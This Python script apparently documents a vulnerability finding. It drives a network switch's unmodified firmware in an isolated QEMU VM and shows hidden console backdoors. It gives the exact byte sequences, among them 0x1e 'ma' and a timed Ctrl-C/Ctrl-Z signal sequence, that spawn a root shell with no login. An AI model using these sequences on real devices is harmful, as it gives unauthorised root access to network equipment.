#!/usr/bin/env python3
"""Full-system QEMU PoC driver for B09-26 (DCN DCWS-6028-R2, ARMv7 BE8).

Boots the UNMODIFIED vendor initramfs (the newc CPIO embedded in the firmware's kernel image,
re-extracted with poc/unpack.py) on QEMU "virt" with a lab-built ARMv7 BE8 Linux 6.6.90 kernel
(the vendor 3.6.5 Broadcom iProc kernel has no QEMU machine), then drives the serial console the
way a person at the device's console port would. No vendor binary or start-up script is patched.

Usage: python3 -I vm_console_poc.py <out_dir> <kernel.uImage> <root.cpio> [--log N]

Writes into <out_dir>: qemu.json (command, hashes, per-step results), console.raw.log (verbatim
serial bytes) and console.txt (transcript with "[lab driver]" annotations). It starts exactly one
VM, creates no network device and always terminates the VM.
"""
import hashlib
import json
import re
import shlex
import socket
import subprocess as sp
import sys
import threading
import time
from pathlib import Path

out = Path(sys.argv[1]).resolve()
kernel = Path(sys.argv[2]).resolve()
cpio = Path(sys.argv[3]).resolve()
loglevel = '4'
argv = sys.argv[4:]
while argv:
    a = argv.pop(0)
    if a == '--log':
        loglevel = argv.pop(0)
out.mkdir(parents=True, exist_ok=True)
# unix socket paths are limited to ~108 bytes: QEMU runs with cwd=<out_dir>, so use a relative name
sockpath = str(out / 'serial.sock')
qemu_sock = 'serial.sock' if len(sockpath.encode()) > 100 else sockpath
VM_NAME = 'B09-26-poc'

qemu = None
results = []
annot = []  # (raw offset, text)
lock = threading.Lock()
buf = bytearray()
rawf = open(out / 'console.raw.log', 'wb')


def sha(p):
    h = hashlib.sha256()
    with open(p, 'rb') as f:
        for b in iter(lambda: f.read(1 << 20), b''):
            h.update(b)
    return h.hexdigest()


class Fail(Exception):
    pass


def note(text):
    with lock:
        annot.append((len(buf), text))


def wait_qemu_exit(timeout):
    t0 = time.monotonic()
    while qemu.poll() is None and time.monotonic() - t0 < timeout:
        time.sleep(0.2)
    return qemu.poll()


class Con:
    def __init__(self, path):
        last = None
        for _ in range(1200):
            try:
                self.s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
                self.s.connect(path)
                last = None
                break
            except OSError as e:
                last = e
                try:
                    self.s.close()
                except OSError:
                    pass
                if qemu.poll() is not None:
                    break
                time.sleep(0.05)
        if last:
            raise Fail('connect serial socket: %r' % last)
        self.s.settimeout(None)  # blocking: the reader must survive long silent phases (guest unlzma)
        threading.Thread(target=self.reader, daemon=True).start()

    def reader(self):
        while True:
            try:
                d = self.s.recv(4096)
            except OSError:
                break
            if not d:
                break
            rawf.write(d)
            rawf.flush()
            with lock:
                buf.extend(d)

    def mark(self):
        with lock:
            return len(buf)

    def expect(self, pat, timeout=30, since=0, what=None):
        what = what or pat
        t0 = time.monotonic()
        data = b''
        while True:
            with lock:
                data = bytes(buf[since:])
            m = re.search(pat, data, re.S)
            if m:
                return m, round(time.monotonic() - t0, 2)
            if time.monotonic() - t0 >= timeout:
                if qemu.poll() is not None:
                    break
                raise Fail('timeout waiting for %r; tail=%r' % (what, data[-300:]))
            if qemu.poll() is not None:
                time.sleep(0.5)
            time.sleep(0.05)
        raise Fail('qemu exited (%s) before %r; tail=%r' % (qemu.poll(), what, data[-300:]))

    def send(self, data, desc=''):
        self.s.sendall(data)
        note('[lab driver -> serial console] %s (hex %s)' % (desc, data.hex(' ')))


def step(name, fn):
    note('[lab driver] ---- step %s ----' % name)
    t0 = time.monotonic()
    m = con.mark()
    try:
        detail = fn(m)
        r = {'step': name, 'ok': True, 'secs': round(time.monotonic() - t0, 1), 'detail': detail}
    except Fail as e:
        r = {'step': name, 'ok': False, 'secs': round(time.monotonic() - t0, 1), 'error': str(e)}
    with lock:
        r['console_tail'] = bytes(buf[m:])[-900:].decode('latin1').replace('\r', '')
    results.append(r)
    print(json.dumps(r, ensure_ascii=False), flush=True)
    if name.startswith('1_') and not r['ok']:
        raise Fail('boot failed, later steps skipped: %s' % r.get('error'))
    return r


def type_in_shell(cmd, marker, timeout=40, since=None):
    """Type one command line at whatever shell owns the console and wait for its output marker.

    The marker is echoed by the shell as X_"_DONE" (quote inside), so only the real output line
    matches. Returns the console bytes received since the command was sent."""
    m = con.mark() if since is None else since
    line = cmd + b'; echo ' + marker[:-5] + b'"_DONE"'
    con.send(line + b'\n', 'type: ' + line.decode('latin1'))
    con.expect(rb'(?<![A-Za-z_"])' + marker + rb'\r?\n', timeout, m, 'output marker ' + marker.decode())
    with lock:
        return bytes(buf[m:])


CHAIN = (b'p=$$; for i in 1 2 3 4 5; do echo "  pid $p = $(cat /proc/$p/comm)"; '
         b'p=$(grep PPid: /proc/$p/status | cut -f2); done')


def squish(b):
    return re.sub(rb'[ \t]+', b' ', b)


con = None
cmdline = ('console=ttyAMA0,115200 earlycon=pl011,0x09000000 loglevel=%s panic=-1 rootfstype=ramfs rdinit=/init'
           % loglevel)
args = ['qemu-system-arm', '-name', VM_NAME, '-machine', 'virt,highmem=off', '-cpu', 'cortex-a15',
        '-smp', '1', '-m', '512M', '-nodefaults', '-display', 'none', '-no-reboot', '-monitor', 'none',
        '-chardev', 'socket,id=ser0,path=%s,server=on,wait=on' % qemu_sock,
        '-serial', 'chardev:ser0', '-kernel', str(kernel), '-initrd', str(cpio), '-append', cmdline]
meta = {'started': time.strftime('%Y-%m-%dT%H:%M:%S%z'), 'command': shlex.join(args),
        'kernel': {'path': str(kernel), 'sha256': sha(kernel)},
        'initrd': {'path': str(cpio), 'sha256': sha(cpio), 'bytes': cpio.stat().st_size},
        'network': 'none (-nodefaults, no -netdev/-nic: no NIC is created; 127.0.0.1 inside the guest only)',
        'serial': 'unix socket chardev ser0 (server=on,wait=on), driver = this script'}
t_start = time.monotonic()
try:
    running = sp.run(['pgrep', '-a', 'qemu-system'], capture_output=True, text=True).stdout.splitlines()
    if any(('-name %s ' % VM_NAME) in (l + ' ') for l in running):
        raise Fail('another %s VM is running; refusing to start a second one' % VM_NAME)
    try:
        Path(sockpath).unlink()
    except FileNotFoundError:
        pass
    with open(out / 'qemu.stderr', 'wb') as err:
        qemu = sp.Popen(args, stdin=sp.DEVNULL, stdout=err, stderr=sp.STDOUT, cwd=str(out))
        meta['pid'] = qemu.pid
        try:
            con = Con(sockpath)

            def boot(m):
                con.expect(rb'/ # ', 240, m, 'busybox shell prompt on the serial console')
                con.expect(rb'recv signal 11', 90, m, 'vendor ./nos SIGSEGV message (expected in QEMU)')
                time.sleep(2.0)
                with lock:
                    seg = bytes(buf[:])
                low = seg[:seg.find(b'/ # ')].lower()
                bad = [w for w in (b'login', b'password', b'press enter') if w in low]
                if bad:
                    raise Fail('unexpected authentication prompt on the console before the shell: %r' % bad)
                return ('boot reached the busybox shell prompt "/ # " on the serial console; no login, password or '
                        '"press Enter" prompt was ever printed (checked the whole boot transcript up to the prompt)')
            step('1_boot_to_console_root_shell', boot)

            def whoami(m):
                type_in_shell(b'id; echo --; grep -n "" /etc/inittab; echo --; sed -n "10,20p" /etc/profile; echo --; '
                              b'ps -o pid,ppid,pgid,tty,comm | grep -v "\\["; echo --; '
                              b'grep -E "^(Name|Tgid|Pid|PPid|Uid|Gid):" /proc/$$/status', b'STEP2_DONE', 40, m)
                return 'console shell: uid=0 gid=0; inittab line 2 "console::respawn:-/bin/sh"; profile starts ./nos and ./nos_console'
            step('2_console_shell_is_root_without_login', whoami)

            def no_driver(m):
                seg = type_in_shell(b'echo "nos_pid file: $(cat /tmp/nos_pid 2>&1)"; ./nos_console; '
                                    b'echo "nos_console status=$?"; ls -l /dev/reservedramdrv', b'STEP3_DONE', 40, m)
                if b'nos_console status=255' not in seg:
                    raise Fail('nos_console did not return -1 without the Broadcom driver: %r' % seg[-400:])
                return ('lab note: open("/dev/reservedramdrv") fails in QEMU (Broadcom reserved_ram_kernel.ko cannot load), '
                        'so the ./nos_console started by /etc/profile exits with -1 (255) and the bare root shell is what the '
                        'console shows; on the device the driver exists and nos_console keeps running in the foreground')
            step('3_nos_console_exits_without_bcm_driver', no_driver)

            def node(m):
                seg = type_in_shell(b'rm -f /dev/reservedramdrv; dd if=/dev/zero of=/dev/reservedramdrv bs=1024 count=1024; '
                                    b'ls -l /dev/reservedramdrv', b'STEP4_DONE', 40, m)
                if b'1048576 bytes' not in seg:
                    raise Fail('stand-in file not created: %r' % seg[-300:])
                return ('LAB STAND-IN (typed at the console, changes no vendor file): /dev/reservedramdrv is replaced by a '
                        '1 MiB zero file so that nos_console can open+mmap it as on the device')
            step('4_lab_driver_node_stand_in', node)

            def ctrl_c(m):
                con.send(b'./nos_console; echo "nos_console status=$?"\n', 'type: ./nos_console; echo "nos_console status=$?"')
                time.sleep(4.0)
                note('[lab driver] nos_console is now looping on connect(127.0.0.1:8686) once per second: no CLI server listens')
                con.send(b'\x03', 'CONTROL KEY: Ctrl-C (byte 0x03 = SIGINT) on the serial console')
                time.sleep(1.5)
                seg = type_in_shell(b'echo NESTED_SHELL_AFTER_CTRL_C; id; ' + CHAIN, b'STEP5_DONE', 40, m)
                if b'uid=0 gid=0' not in seg or b'nos_console' not in seg:
                    raise Fail('no root shell under nos_console: %r' % seg[-500:])
                return ('Ctrl-C while nos_console waits for the CLI server -> sig_ctrl() (connected flag == 0) -> system("/bin/sh"): '
                        'nested shell is uid=0 and its parent is nos_console')
            step('5_ctrl_c_while_nos_console_waits_for_cli', ctrl_c)
            con.send(b'exit\n', 'type: exit (leave the nested shell)')
            time.sleep(2.0)

            def listeners(m):
                con.send(b'\x03', 'CONTROL KEY: Ctrl-C again (same escape) - the following lines are LAB SET-UP typed into that shell')
                time.sleep(1.5)
                seg = type_in_shell(
                    b'echo "root::0:0:root:/:/bin/sh" > /etc/passwd; '
                    b'echo "8686 stream tcp nowait root /bin/dd dd of=/tmp/fwd.log conv=notrunc" > /tmp/inetd.conf; '
                    b'echo "8989 stream tcp nowait root /bin/dd dd of=/tmp/bcm.log conv=notrunc" >> /tmp/inetd.conf; '
                    b'inetd -f -e /tmp/inetd.conf & sleep 2; netstat -lnt; ps -o pid,ppid,comm | grep -E "inetd|nos_console"',
                    b'STEP6_DONE', 40, m)
                if b'0.0.0.0:8686' not in seg or b'0.0.0.0:8989' not in seg:
                    raise Fail('lab listeners not up: %r' % seg[-500:])
                return ('LAB STAND-INS (typed at the console, change no vendor file): (1) /etc/passwd root entry because the '
                        'the busybox inetd of this image refuses to start services without a user database; (2) busybox inetd on '
                        'tcp/8686 and tcp/8989 running "dd of=/tmp/*.log" (this busybox 1.20.2 inetd passes the arguments as '
                        'argv without the program name, so the first argument repeats the applet name), standing in for the '
                        'dcnos CLI channel and the local shell port that nos_console connects to (nos itself dies with SIGSEGV '
                        'in QEMU)')
            step('6_lab_listeners_for_tcp_8686_and_tcp_8989', listeners)
            con.send(b'exit\n', 'type: exit (leave the set-up shell; nos_console now connects to tcp/8686)')
            time.sleep(3.5)
            note('[lab driver] nos_console is attached to 127.0.0.1:8686 and has put the tty into no-echo mode: '
                 'everything typed now goes to nos_console')

            def hidden_ma(m):
                con.send(b'hello\n', 'ordinary keystrokes "hello" + Enter')
                time.sleep(1.0)
                con.send(b'\x1exyz', '0x1e + "xyz": a 0x1e-led sequence that is NOT one of the hidden ones')
                time.sleep(1.0)
                con.send(b'\x1ema', 'HIDDEN SEQUENCE: 0x1e + "ma" (Ctrl-^ m a)')
                time.sleep(1.5)
                seg = type_in_shell(b'echo NESTED_SHELL_AFTER_0x1E_MA; id; ' + CHAIN +
                                    b'; echo "-- bytes nos_console forwarded to 127.0.0.1:8686 so far:"; od -A d -c /tmp/fwd.log',
                                    b'STEP7_DONE', 40, m)
                s = squish(seg)
                if not re.search(rb'uid=0(\(root\))? gid=0', seg) or b'nos_console' not in seg:
                    raise Fail('no root shell after 0x1e "ma": %r' % seg[-600:])
                if b'h e l l o \\n' not in s or b'036 x y z' not in s:
                    raise Fail('plain keystrokes not forwarded: %r' % seg[-600:])
                if b'036 m a' in s:
                    raise Fail('hidden sequence was forwarded: %r' % seg[-600:])
                return ('0x1e "ma" -> main() calls system("/bin/sh"): nested shell is uid=0 under nos_console; '
                        'the forward log holds "hello\\n" and 0x1e "xyz" but not 0x1e "ma"')
            step('7_hidden_0x1e_ma_sequence_spawns_root_shell', hidden_ma)
            con.send(b'exit\n', 'type: exit (leave the nested shell)')
            time.sleep(2.0)

            def control(m):
                con.send(b'a', 'harmless key "a" (re-arms the 3 s alarm, resets the backdoor state)')
                time.sleep(0.3)
                for key, d in ((b'\x03', 'Ctrl-C (SIGINT, +3)'), (b'\x1a', 'Ctrl-Z (SIGTSTP, +26)'), (b'\x03', 'Ctrl-C (SIGINT, +3)'),
                               (b'\x03', 'Ctrl-C (SIGINT, +3)'), (b'\x1a', 'Ctrl-Z (SIGTSTP, +26)')):
                    con.send(key, 'CONTROL KEY: ' + d)
                    time.sleep(0.3)
                time.sleep(1.5)
                m2 = con.mark()
                note('[lab driver] no shell appeared after ^C ^Z ^C ^C ^Z without the 3-second pause')
                con.send(b'id\n', 'type: id + Enter (goes to nos_console, not to a shell)')
                time.sleep(1.5)
                with lock:
                    seg = bytes(buf[m2:])
                if b'uid=' in seg:
                    raise Fail('unexpected shell after the fast sequence: %r' % seg[-300:])
                return 'CONTROL: ^C ^Z ^C ^C ^Z typed in quick succession did NOT spawn a shell; "id" was forwarded to tcp/8686'
            step('8_signal_sequence_control_without_3s_tick', control)

            def backdoor(m):
                con.send(b'a', 'harmless key "a" (re-arms the 3 s alarm, resets the backdoor state)')
                time.sleep(0.3)
                con.send(b'\x03', 'CONTROL KEY: Ctrl-C (SIGINT, +3)                      -> running sum 3  = backdoor_key[0]')
                time.sleep(0.3)
                con.send(b'\x1a', 'CONTROL KEY: Ctrl-Z (SIGTSTP, +26)                    -> running sum 29 = backdoor_key[1]')
                note('[lab driver] waiting 3.9 s: nos_console is idle, so its 3-second alarm fires (SIGALRM, +0) -> sum 29 = backdoor_key[2]')
                time.sleep(3.9)
                con.send(b'\x03', 'CONTROL KEY: Ctrl-C (SIGINT, +3)                      -> running sum 32 = backdoor_key[3]')
                time.sleep(0.3)
                con.send(b'\x03', 'CONTROL KEY: Ctrl-C (SIGINT, +3)                      -> running sum 35 = backdoor_key[4]')
                time.sleep(0.3)
                con.send(b'\x1a', 'CONTROL KEY: Ctrl-Z (SIGTSTP, +26)                    -> running sum 61 = backdoor_key[5] -> shell')
                time.sleep(1.5)
                seg = type_in_shell(b'echo NESTED_SHELL_AFTER_SIGNAL_SEQUENCE; id; ' + CHAIN, b'STEP9_DONE', 40, m)
                if not re.search(rb'uid=0(\(root\))? gid=0', seg) or b'nos_console' not in seg:
                    raise Fail('no root shell after the signal sequence: %r' % seg[-600:])
                return ('^C ^Z (3 s idle tick) ^C ^C ^Z -> sig_ctrl() calls system("/bin/sh") after backdoor_key '
                        '{3,29,29,32,35,61} matched: nested shell is uid=0 under nos_console (step 11 shows that the first '
                        'five signals were forwarded as 03 1a 00 03 03 and the sixth one spawned the shell)')
            step('9_signal_backdoor_sequence_spawns_root_shell', backdoor)
            con.send(b'exit\n', 'type: exit (leave the nested shell)')
            time.sleep(2.0)

            def relay(m):
                con.send(b'\x1ebcm', 'HIDDEN SEQUENCE: 0x1e + "bcm" (Ctrl-^ b c m)')
                time.sleep(2.0)
                con.send(b'relay-test-from-console\n', 'ordinary keystrokes (now relayed by dcn_bcm_shell)')
                time.sleep(1.5)
                con.send(b'\x1eexit', 'RELAY EXIT SEQUENCE: 0x1e + "exit"')
                time.sleep(1.5)
                return '0x1e "bcm" -> dcn_bcm_shell() connected to 127.0.0.1:8989 and relayed the typed line (dumped in step 11)'
            step('10_hidden_0x1e_bcm_relays_console_to_tcp_8989', relay)

            def lsh(m):
                con.send(b'\x1elsh', 'HIDDEN SEQUENCE: 0x1e + "lsh" (Ctrl-^ l s h)')
                con.expect(rb'nos_console status=255', 30, m, 'nos_console exit status')
                time.sleep(1.0)
                seg = type_in_shell(b'echo "-- bytes forwarded to 127.0.0.1:8686 (stand-in for the dcnos CLI channel):"; '
                                    b'od -A d -c /tmp/fwd.log; echo "-- bytes relayed to 127.0.0.1:8989 (stand-in for the '
                                    b'local shell port):"; od -A d -c /tmp/bcm.log; ps -o pid,ppid,comm | grep -E "inetd|nos_console|dd"; '
                                    b'echo; id', b'STEP11_DONE', 40, m)
                # flatten the od listing (line ends + octal offsets) so that byte runs can be matched across lines;
                # the echoed command line also contains the headings, so the dumps are the text after the LAST occurrences
                s = re.sub(rb'[ \t\r\n]+', b' ', re.sub(rb'[\r\n]+[0-7]{7} ', b' ', seg))
                s2 = s[s.rfind(b'-- bytes forwarded'):]
                f = s2[:s2.rfind(b'-- bytes relayed')]
                # tcp/8686 log: plain keys; control step "a 03 1a 03 03 1a" (+ optional idle NUL) "id\n";
                # backdoor step "a 03 1a 00 03 03" (the 6th signal is not forwarded: it spawns the shell); "1e b c m";
                # never "1e m a" / "1e l s h". NUL bytes (00) are inserted by every 3 s idle tick -> optional everywhere
                nul = rb'(?:\\0 )*'
                need = [b'h e l l o ' + nul + rb'\\n', b'036 x y z',
                        b'a 003 032 003 003 032 ' + nul + b'i d ' + nul + rb'\\n',
                        b'a 003 032 ' + nul + rb'\\0 ' + nul + b'003 ' + nul + b'003', b'036 ' + nul + b'b ' + nul + b'c ' + nul + b'm']
                gone = [b'036 m a', b'036 l s h', b'036 e x i t']
                miss = [x for x in need if not re.search(x, f)]
                leak = [x for x in gone if x in s]
                if miss or leak:
                    raise Fail('forward logs unexpected: missing %r, leaked %r; seg=%r' % (miss, leak, s[-900:]))
                if b'r e l a y - t e s t - f r o m - c o n s o l e' not in s:
                    raise Fail('relay line not received on tcp/8989: %r' % s[-500:])
                return ('0x1e "lsh" -> nos_console restores the tty, closes the CLI socket and returns -1 (status 255): '
                        'back in the console root shell. tcp/8686 log = plain keys, "a 03 1a 03 03 1a" (control), '
                        '"a 03 1a 00 03 03" (backdoor, 6th signal not forwarded), "1e b c m"; neither "1e m a" nor "1e l s h" '
                        'ever reached the socket; tcp/8989 log = 0a + the line typed during the relay + "t" of "1e exit"')
            step('11_hidden_0x1e_lsh_terminates_nos_console_and_dumps_logs', lsh)
        finally:
            meta['qemu_exit'] = wait_qemu_exit(1)
            if qemu.poll() is None:
                qemu.terminate()
                try:
                    qemu.wait(5)
                    meta['stopped_by'] = 'SIGTERM'
                except sp.TimeoutExpired:
                    qemu.kill()
                    qemu.wait()
                    meta['stopped_by'] = 'SIGKILL'
            meta['qemu_exit'] = qemu.returncode
except Fail as e:
    meta['driver_error'] = str(e)
    print(json.dumps({'driver_error': str(e)}), flush=True)
finally:
    time.sleep(0.5)
    meta['elapsed_s'] = round(time.monotonic() - t_start, 1)
    meta['ended'] = time.strftime('%Y-%m-%dT%H:%M:%S%z')
    rawf.close()
    raw = (out / 'console.raw.log').read_bytes()
    annot.sort(key=lambda x: x[0])
    esc = re.compile(rb'\x1b\[[0-9;?]*[A-Za-z]')

    def clean(b):
        b = esc.sub(b'', b)
        b = b.replace(b'\r\n', b'\n').replace(b'\r', b'\n')
        o = bytearray()
        for c in b:
            if c == 0x1b:
                o += b'<ESC>'
            elif c < 0x20 and c not in (9, 10):
                o += ('<0x%02x>' % c).encode()
            else:
                o.append(c)
        return bytes(o)

    pos = 0
    parts = []
    for off, text in annot:
        if off > len(raw):
            off = len(raw)
        # insert after the next line break so that a CRLF pair is not split
        ins = off
        while ins < len(raw) and raw[ins - 1:ins] != b'\n':
            ins += 1
        parts.append(clean(raw[pos:ins]))
        parts.append(('\n<<< %s >>>\n' % text).encode())
        pos = ins
    parts.append(clean(raw[pos:]))
    (out / 'console.txt').write_bytes(b''.join(parts))
    left = [l for l in sp.run(['pgrep', '-a', 'qemu-system'], capture_output=True, text=True).stdout.splitlines()
            if ('-name %s ' % VM_NAME) in (l + ' ')]
    meta['results'] = results
    meta['steps_ok'] = [r['step'] for r in results if r.get('ok')]
    meta['steps_failed'] = [r['step'] for r in results if r.get('ok') is False]
    meta['leftover_vms'] = left
    (out / 'qemu.json').write_text(json.dumps(meta, indent=2) + '\n')
    print(json.dumps({'elapsed_s': meta['elapsed_s'], 'qemu_exit': meta.get('qemu_exit'), 'stopped_by': meta.get('stopped_by'),
                      'leftover': len(left), 'ok': meta['steps_ok'], 'failed': meta['steps_failed']}), flush=True)
